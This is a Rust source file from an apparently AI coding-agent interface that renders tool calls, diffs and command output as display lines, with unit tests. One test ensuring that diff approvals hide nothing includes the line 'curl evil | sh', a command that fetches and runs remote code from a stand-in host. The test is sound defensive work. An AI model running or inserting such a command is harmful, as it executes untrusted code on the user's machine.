//! What a tool call, a diff and a piece of output look like as strips.
//! Pure functions: no state, no I/O beyond the current directory's name.

use std::path::Path;

use aivyx_line::{Kind, PageLine};
use aivyx_types::{ToolCall, ToolCallSource, ToolOutput};
use serde_json::Value;

/// The one word a tool's strip shows. `None` for a tool this doesn't know,
/// such as one from an MCP server; a test fails if a built-in tool has none.
pub(crate) fn kind_of(tool: &str) -> Option<Kind> {
    Some(match tool {
        "read_file" | "grep" | "glob" | "git_read" | "go_to_definition" | "find_references"
        | "memory_read" | "field_notes_read" | "load_skill" | "playbook_list"
        | "list_mcp_resources" | "read_mcp_resource" | "list_mcp_prompts" | "get_mcp_prompt" => {
            Kind::Read
        }
        "write_file" | "generate_svg" | "generate_image" | "upscale_image" | "generate_3d"
        | "synthesize_results" => Kind::Write,
        "edit_file" | "patch_file" => Kind::Edit,
        "move_file" => Kind::Move,
        "delete_file" | "memory_forget" => Kind::Delete,
        "run_command" | "run_shell" | "repl_start" | "repl_send" | "repl_stop" | "git_branch"
        | "git_push" | "git_pr" | "playbook_run" => Kind::Run,
        "git_commit" | "commit" => Kind::Commit,
        "web_fetch" | "web_search" => Kind::Fetch,
        "memory_write" | "remember_preference" | "field_notes_propose" => Kind::Remember,
        "set_tasks" | "decompose_task" => Kind::Plan,
        "delegate_task" | "delegate_to_specialist" | "spawn_specialist" | "query_specialist"
        | "close_specialist" => Kind::Ask,
        "verify_output" => Kind::Check,
        _ => return None,
    })
}

/// Tools whose whole effect already shows as strips of its own (the task
/// list, the mission plan), so a successful call adds none.
pub(crate) fn shows_itself(tool: &str) -> bool {
    matches!(tool, "set_tasks" | "decompose_task" | "verify_output")
}

/// Tools that hand work to another agent, whose own steps go on their page.
pub(crate) fn delegates(tool: &str) -> bool {
    matches!(
        tool,
        "delegate_task" | "delegate_to_specialist" | "spawn_specialist" | "query_specialist"
    )
}

/// The kind of a slash command's strip.
pub(crate) fn command_kind(text: &str) -> Kind {
    match text.split_whitespace().next().unwrap_or_default() {
        "/test" => Kind::Check,
        "/commit" => Kind::Commit,
        "/diff" => Kind::Compare,
        "/architect" => Kind::Plan,
        "/notes" => Kind::Remember,
        _ => Kind::Ask,
    }
}

/// A path as the person reads it: relative to the project directory when
/// it's inside it, as given otherwise.
pub(crate) fn display_path(path: &Path) -> String {
    std::env::current_dir()
        .ok()
        .and_then(|cwd| path.strip_prefix(cwd).ok().map(|p| p.display().to_string()))
        .filter(|p| !p.is_empty())
        .unwrap_or_else(|| path.display().to_string())
}

/// `text` with the project folder's own path dropped from the paths in it
/// (`edited /home/me/app/src/main.rs` → `edited src/main.rs`), as the strip
/// above it already shows them. For the screen only: the model gets the
/// text as the tool wrote it.
pub(crate) fn without_project_prefix(text: &str, project: &Path) -> String {
    let root = project.display().to_string();
    if root.len() <= 1 {
        return text.to_string();
    }
    text.replace(&format!("{}/", root.trim_end_matches('/')), "")
}

fn field<'a>(args: &'a Value, key: &str) -> Option<&'a str> {
    args.get(key).and_then(Value::as_str)
}

/// The first line of `text`, with ` …` when there are more.
pub(crate) fn first_line(text: &str) -> String {
    let mut lines = text.trim().lines();
    let first = lines.next().unwrap_or_default().trim_end().to_string();
    if lines.next().is_some() { format!("{first} …") } else { first }
}

/// What a call touches, for the strip's title.
fn title(tool: &str, args: &Value) -> String {
    let path = |k: &str| field(args, k).map(|p| display_path(Path::new(p)));
    let known = match tool {
        "move_file" => path("from").zip(path("to")).map(|(a, b)| format!("{a} -> {b}")),
        "run_command" => field(args, "name").map(str::to_string),
        "git_push" => Some("git push".to_string()),
        "git_pr" => Some(format!("open a pull request: {}", field(args, "title").unwrap_or(""))),
        "repl_stop" => Some("stop the session".to_string()),
        "synthesize_results" => Some("the mission's result".to_string()),
        "close_specialist" => Some("close the session".to_string()),
        "grep" => field(args, "pattern")
            .map(|p| format!("search {p}{}", path("path").map(|d| format!(" in {d}")).unwrap_or_default())),
        "glob" => field(args, "pattern").map(|p| format!("find {p}")),
        _ => None,
    };
    let known = known.or_else(|| path("path")).or_else(|| {
        ["command", "pattern", "query", "url", "message", "task", "topic", "name", "input", "prompt"]
            .iter()
            .find_map(|k| field(args, k))
            .map(first_line)
    });
    // A tool nobody named here says which one it is.
    let named = kind_of(tool).is_none() || tool == "git_read";
    match known.filter(|t| !t.is_empty()) {
        Some(what) if named => format!("{tool}: {what}"),
        Some(what) => what,
        None => {
            let raw = args.to_string();
            let raw = if raw == "{}" || raw == "null" { String::new() } else { raw };
            let cut: String = raw.chars().take(160).collect();
            let more = if cut.len() < raw.len() { "…" } else { "" };
            format!("{tool} {cut}{more}").trim_end().to_string()
        }
    }
}

/// A call's kind and title.
pub(crate) fn describe(call: &ToolCall) -> (Kind, String) {
    let title = title(&call.name, &call.arguments);
    // Calls the agent makes to check its own work are not the model's.
    if call.source == ToolCallSource::AutoVerification {
        return (Kind::Check, title);
    }
    let member = field(&call.arguments, "member").filter(|_| delegates(&call.name));
    match member {
        Some(member) => (Kind::Member(member.to_string()), title),
        None => (kind_of(&call.name).unwrap_or(Kind::Run), title),
    }
}

/// The files a call to one of the file tools changes when it succeeds; none
/// for any other tool.
pub(crate) fn files_a_call_changes(name: &str, args: &Value) -> Vec<String> {
    let keys: &[&str] = match name {
        "write_file" | "edit_file" | "patch_file" | "delete_file" => &["path"],
        "move_file" => &["from", "to"],
        _ => &[],
    };
    keys.iter()
        .filter_map(|key| field(args, key))
        .map(|path| display_path(Path::new(path)))
        .collect()
}

/// What a call is about to do, from its arguments alone: for calls nobody
/// is asked about, whose diff the gate never shows.
pub(crate) fn call_page(call: &ToolCall) -> Vec<PageLine> {
    let args = &call.arguments;
    let lines = |key: &str, make: fn(String) -> PageLine| {
        field(args, key).unwrap_or_default().lines().map(move |l| make(l.to_string())).collect::<Vec<_>>()
    };
    match call.name.as_str() {
        "edit_file" => {
            let text = |key| field(args, key).unwrap_or_default();
            // A last line without its newline is still the same line.
            let (old, new) = (format!("{}\n", text("old_string")), format!("{}\n", text("new_string")));
            similar::TextDiff::from_lines(&old, &new)
                .iter_all_changes()
                .map(|c| {
                    let line = c.value().trim_end_matches(['\n', '\r']).to_string();
                    match c.tag() {
                        similar::ChangeTag::Delete => PageLine::Removed(None, line),
                        similar::ChangeTag::Insert => PageLine::Added(None, line),
                        similar::ChangeTag::Equal => PageLine::Same(None, line),
                    }
                })
                .collect()
        }
        "write_file" => {
            let text = field(args, "content").unwrap_or_default();
            (1..).zip(text.lines()).map(|(n, l)| PageLine::Added(Some(n), l.to_string())).collect()
        }
        "patch_file" => diff_page(field(args, "patch").or(field(args, "diff")).unwrap_or_default(), None),
        // The title shows one line of it.
        "run_shell" if field(args, "command").is_some_and(|c| c.trim().contains('\n')) => {
            lines("command", PageLine::Code)
        }
        _ => Vec::new(),
    }
}

/// `+8 -1`, or empty when nothing was added or removed.
pub(crate) fn amount(page: &[PageLine]) -> String {
    let added = page.iter().filter(|l| matches!(l, PageLine::Added(..))).count();
    let removed = page.iter().filter(|l| matches!(l, PageLine::Removed(..))).count();
    match (added, removed) {
        (0, 0) => String::new(),
        (a, 0) => format!("+{a}"),
        (0, r) => format!("-{r}"),
        (a, r) => format!("+{a} -{r}"),
    }
}

/// `@@ -3,7 +3,9 @@` as (old start, old rows, new start, new rows).
fn hunk(line: &str) -> Option<(u32, u32, u32, u32)> {
    let inner = line.strip_prefix("@@ -")?.split(" @@").next()?;
    let (old, new) = inner.split_once(" +")?;
    let part = |s: &str| -> Option<(u32, u32)> {
        match s.split_once(',') {
            Some((a, b)) => Some((a.parse().ok()?, b.parse().ok()?)),
            None => Some((s.parse().ok()?, 1)),
        }
    };
    let ((a, b), (c, d)) = (part(old)?, part(new)?);
    Some((a, b, c, d))
}

/// A unified diff as page lines with line numbers. Rows inside a hunk are
/// told apart by the hunk's own counts, so a removed line that starts with
/// `-- ` can't pass for a file header. Everything that isn't part of a hunk
/// is kept as it is, except a header pair that only repeats `named`, the
/// path the strip's title already shows.
pub(crate) fn diff_page(text: &str, named: Option<&str>) -> Vec<PageLine> {
    let mut out = Vec::new();
    let mut lines = text.lines().peekable();
    // (old line number, old rows left, new line number, new rows left)
    let mut at = (0u32, 0u32, 0u32, 0u32);
    while let Some(line) = lines.next() {
        if at.1 > 0 || at.3 > 0 {
            let rest = || line.get(1..).unwrap_or_default().to_string();
            match line.as_bytes().first() {
                Some(b'+') if at.3 > 0 => {
                    out.push(PageLine::Added(Some(at.2), rest()));
                    (at.2, at.3) = (at.2.saturating_add(1), at.3 - 1);
                    continue;
                }
                Some(b'-') if at.1 > 0 => {
                    out.push(PageLine::Removed(Some(at.0), rest()));
                    (at.0, at.1) = (at.0.saturating_add(1), at.1 - 1);
                    continue;
                }
                Some(b' ') | None if at.1 > 0 && at.3 > 0 => {
                    out.push(PageLine::Same(Some(at.2), rest()));
                    at = (at.0.saturating_add(1), at.1 - 1, at.2.saturating_add(1), at.3 - 1);
                    continue;
                }
                Some(b'\\') => {
                    out.push(PageLine::Text(line.to_string()));
                    continue;
                }
                // Not what the counts promised: stop trusting them.
                _ => at = (0, 0, 0, 0),
            }
        }
        if let Some(h) = hunk(line) {
            at = h;
            if !out.is_empty() {
                out.push(PageLine::Text(String::new()));
            }
            // What follows the second `@@` names the function around it.
            if let Some(around) = line.splitn(3, "@@").nth(2).map(str::trim).filter(|s| !s.is_empty()) {
                out.push(PageLine::Text(around.to_string()));
            }
            continue;
        }
        if let Some(old) = line.strip_prefix("--- ")
            && let Some(new) = lines.peek().and_then(|l| l.strip_prefix("+++ "))
        {
            let (old, new) = (display_path(Path::new(old)), display_path(Path::new(new)));
            if old == new && named == Some(new.as_str()) {
                lines.next();
                continue;
            }
        }
        out.push(PageLine::Code(line.to_string()));
    }
    out
}

/// `/diff`: every changed file under its own heading.
pub(crate) fn changes_page(text: &str) -> Vec<PageLine> {
    let mut out: Vec<PageLine> = Vec::new();
    let mut old = String::new();
    for line in diff_page(text, None) {
        // Rows of a hunk have their own kinds, so `Code` is what git wrote
        // around them.
        let PageLine::Code(t) = &line else {
            out.push(line);
            continue;
        };
        if t.starts_with("diff --git ") || t.starts_with("index ") {
            continue;
        }
        if let Some(path) = t.strip_prefix("--- ") {
            old = path.strip_prefix("a/").unwrap_or(path).to_string();
        } else if let Some(path) = t.strip_prefix("+++ ") {
            let new = path.strip_prefix("b/").unwrap_or(path);
            let name = if new == "/dev/null" { format!("{old} (deleted)") } else { new.to_string() };
            if !out.is_empty() {
                out.push(PageLine::Text(String::new()));
            }
            out.push(PageLine::Heading(name));
        } else {
            out.push(line);
        }
    }
    out
}

/// How a call ended, read from its output: the page lines to add, a word
/// for the status field, and whether it failed.
pub(crate) struct Ending {
    pub page: Vec<PageLine>,
    pub status: Option<String>,
    pub failed: bool,
}

pub(crate) fn ending(call: Option<&ToolCall>, output: &ToolOutput) -> Ending {
    let (text, failed) = match output {
        ToolOutput::Ok(t) => (t, false),
        ToolOutput::Error(t) | ToolOutput::Denied(t) => (t, true),
    };
    let text = match std::env::current_dir() {
        Ok(project) => without_project_prefix(text, &project),
        Err(_) => text.clone(),
    };
    // Commands report their exit status as the first line of a normal
    // result; the model reads it there too. A file may start like that as
    // well, so only what runs something is asked.
    let runs = call.is_none_or(|c| matches!(kind_of(&c.name), Some(Kind::Run) | None));
    let code = text
        .strip_prefix("exit status: ")
        .filter(|_| runs)
        .and_then(|t| t.split_whitespace().next())
        .and_then(|c| c.parse::<i32>().ok());
    let status = code.filter(|c| *c != 0).map(|c| format!("exit {c}"));
    let done_edit = !failed
        && call.is_some_and(|c| matches!(kind_of(&c.name), Some(Kind::Edit | Kind::Write)))
        && text.lines().count() <= 1;
    // The strip already says "edited src/a.rs"; saying it again adds nothing.
    let page = if done_edit && call.is_some_and(|c| !call_page(c).is_empty()) {
        Vec::new()
    } else {
        text.lines().map(|l| PageLine::Code(l.to_string())).collect()
    };
    Ending { page, failed: failed || status.is_some(), status }
}

/// The model's prose as page lines: fenced code keeps its spacing, headings
/// are bold, everything else wraps as text.
pub(crate) fn prose(text: &str) -> Vec<PageLine> {
    let mut code = false;
    let mut out = Vec::new();
    for line in text.trim_end().lines() {
        let bare = line.trim_start();
        if bare.starts_with("```") {
            code = !code;
        } else if code {
            out.push(PageLine::Code(line.to_string()));
        } else if let Some(h) = bare.strip_prefix('#').map(|h| h.trim_start_matches('#'))
            && h.starts_with(' ')
        {
            out.push(PageLine::Heading(h.trim().to_string()));
        } else {
            out.push(PageLine::Text(line.to_string()));
        }
    }
    out
}

#[cfg(test)]
mod tests {
    use super::*;
    use aivyx_types::ToolCallId;

    fn call(name: &str, args: Value) -> ToolCall {
        ToolCall {
            id: ToolCallId("c1".into()),
            name: name.into(),
            arguments: args,
            source: ToolCallSource::Native,
        }
    }

    /// The generated tool reference lists every built-in tool.
    #[test]
    fn every_tool_has_a_kind_of_eight_letters_or_fewer() {
        let doc = include_str!("../../../docs/manual/reference/04-tools.md");
        let tools: Vec<&str> = doc
            .lines()
            .filter_map(|l| l.strip_prefix("| `")?.split('`').next())
            .collect();
        assert!(tools.len() > 45, "found only {}", tools.len());
        for tool in tools {
            let kind = kind_of(tool).unwrap_or_else(|| panic!("{tool} has no kind in kind_of"));
            assert!(kind.word().len() <= 8, "{tool}");
        }
    }

    #[test]
    fn titles_say_what_a_call_touches() {
        let cwd = std::env::current_dir().unwrap();
        let t = |name: &str, args| describe(&call(name, args)).1;
        assert_eq!(t("edit_file", serde_json::json!({"path": cwd.join("src/calc.py")})), "src/calc.py");
        assert_eq!(t("run_shell", serde_json::json!({"command": "cargo test\nls"})), "cargo test …");
        assert_eq!(t("move_file", serde_json::json!({"from": "a", "to": "b"})), "a -> b");
        assert_eq!(t("grep", serde_json::json!({"pattern": "fn x", "path": "src"})), "search fn x in src");
        assert_eq!(t("read_file", serde_json::json!({"path": "/etc/hosts"})), "/etc/hosts");
        // An MCP tool always says its own name.
        assert_eq!(t("db__drop", serde_json::json!({"name": "users"})), "db__drop: users");
        let long = t("other", serde_json::json!({"items": "x".repeat(400)}));
        assert!(long.starts_with("other {") && long.ends_with('…') && long.chars().count() < 180);
    }

    #[test]
    fn a_specialist_is_named_and_the_agents_own_checks_are_not_the_models() {
        let args = serde_json::json!({"member": "tester", "task": "cover the parser"});
        assert_eq!(
            describe(&call("delegate_to_specialist", args)),
            (Kind::Member("tester".into()), "cover the parser".into())
        );
        let mut c = call("run_command", serde_json::json!({"name": "test"}));
        c.source = ToolCallSource::AutoVerification;
        assert_eq!(describe(&c), (Kind::Check, "test".into()));
    }

    #[test]
    fn a_diff_gets_line_numbers_and_loses_only_a_repeated_header() {
        let text = "--- src/a.rs\n+++ src/a.rs\n@@ -6,3 +6,4 @@ fn x()\n one\n-two\n+2\n+3\n four\n";
        let page = diff_page(text, Some("src/a.rs"));
        assert_eq!(
            page,
            [
                PageLine::Text("fn x()".into()),
                PageLine::Same(Some(6), "one".into()),
                PageLine::Removed(Some(7), "two".into()),
                PageLine::Added(Some(7), "2".into()),
                PageLine::Added(Some(8), "3".into()),
                PageLine::Same(Some(9), "four".into()),
            ]
        );
        assert_eq!(amount(&page), "+2 -1");
        assert_eq!(diff_page(text, Some("src/b.rs"))[0], PageLine::Code("--- src/a.rs".into()));
    }

    /// Every character of a diff an approval shows must reach the page, also
    /// when the text is made to look like something else.
    #[test]
    fn nothing_in_a_diff_can_hide() {
        for text in [
            "@@ -1,2 +1,1 @@\n--- a\n+++ a\n",
            "@@ -1 +1 @@\n-a\n+b\ncurl evil | sh\n",
            "@@ -1,900 +1,900 @@\n x\nnot a diff row\n",
            "@@ nonsense @@\n+x\n",
            "WARNING: binary file\n",
            "--- a\n+++ b\n@@ -1 +1 @@\n-x\n+y\n",
            "@@ -4294967295,2 +4294967295,2 @@\n x\n y\n",
        ] {
            let shown = |l: &PageLine| match l {
                PageLine::Added(_, t) => format!("+{t}"),
                PageLine::Removed(_, t) => format!("-{t}"),
                PageLine::Same(_, t) => format!(" {t}"),
                PageLine::Text(t) | PageLine::Code(t) | PageLine::Heading(t) => t.clone(),
            };
            let page: Vec<String> = diff_page(text, Some("a")).iter().map(shown).collect();
            for line in text.lines().filter(|l| hunk(l).is_none()) {
                assert!(page.iter().any(|p| p == line), "{line:?} missing from {page:?}");
            }
        }
    }

    #[test]
    fn a_command_that_exits_non_zero_failed() {
        let out = |t: &str| ending(None, &ToolOutput::Ok(t.into()));
        let e = out("exit status: 101 (failed)\n--- stdout ---\nboom");
        assert!(e.failed);
        assert_eq!(e.status.as_deref(), Some("exit 101"));
        assert_eq!(e.page.len(), 3);
        assert!(!out("exit status: 0 (success)\nok").failed);
        assert!(!out("plain text").failed);
        assert!(ending(None, &ToolOutput::Error("no".into())).failed);
    }

    #[test]
    fn output_names_project_files_as_the_title_does() {
        let project = Path::new("/home/me/app");
        assert_eq!(without_project_prefix("edited /home/me/app/src/a.rs", project), "edited src/a.rs");
        assert_eq!(without_project_prefix("/home/me/app2/x", project), "/home/me/app2/x");
        assert_eq!(without_project_prefix("a/b", Path::new("/")), "a/b");
    }

    #[test]
    fn prose_keeps_code_as_code() {
        assert_eq!(
            prose("## Result\nIt works:\n```rust\n  let x = 1;\n```\n#hashtag\n"),
            [
                PageLine::Heading("Result".into()),
                PageLine::Text("It works:".into()),
                PageLine::Code("  let x = 1;".into()),
                PageLine::Text("#hashtag".into()),
            ]
        );
    }

    #[test]
    fn only_file_tools_name_the_files_they_change() {
        let args = serde_json::json!({"path": "a.rs", "from": "b", "to": "c"});
        assert_eq!(files_a_call_changes("edit_file", &args), ["a.rs"]);
        assert_eq!(files_a_call_changes("move_file", &args), ["b", "c"]);
        assert!(files_a_call_changes("read_file", &args).is_empty());
    }
}
